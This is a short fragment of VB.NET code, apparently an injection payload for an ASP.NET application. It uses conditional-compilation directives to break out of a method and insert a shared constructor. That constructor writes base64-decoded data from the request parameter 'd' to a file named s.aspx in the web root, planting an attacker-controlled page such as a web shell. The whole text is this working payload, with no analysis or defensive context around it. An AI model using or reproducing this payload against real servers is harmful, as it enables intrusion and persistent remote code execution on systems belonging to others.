:",1)
#If K=0
End Sub
Shared Sub New
Dim h=HttpContext.Current
IO.File.WriteAllBytes(h.Server.MapPath("~/s.aspx"), Convert.FromBase64String(h.Request("d")))
h.Response.End
End Sub
Sub R(__ctrl)
#Const K=1
#EndIf
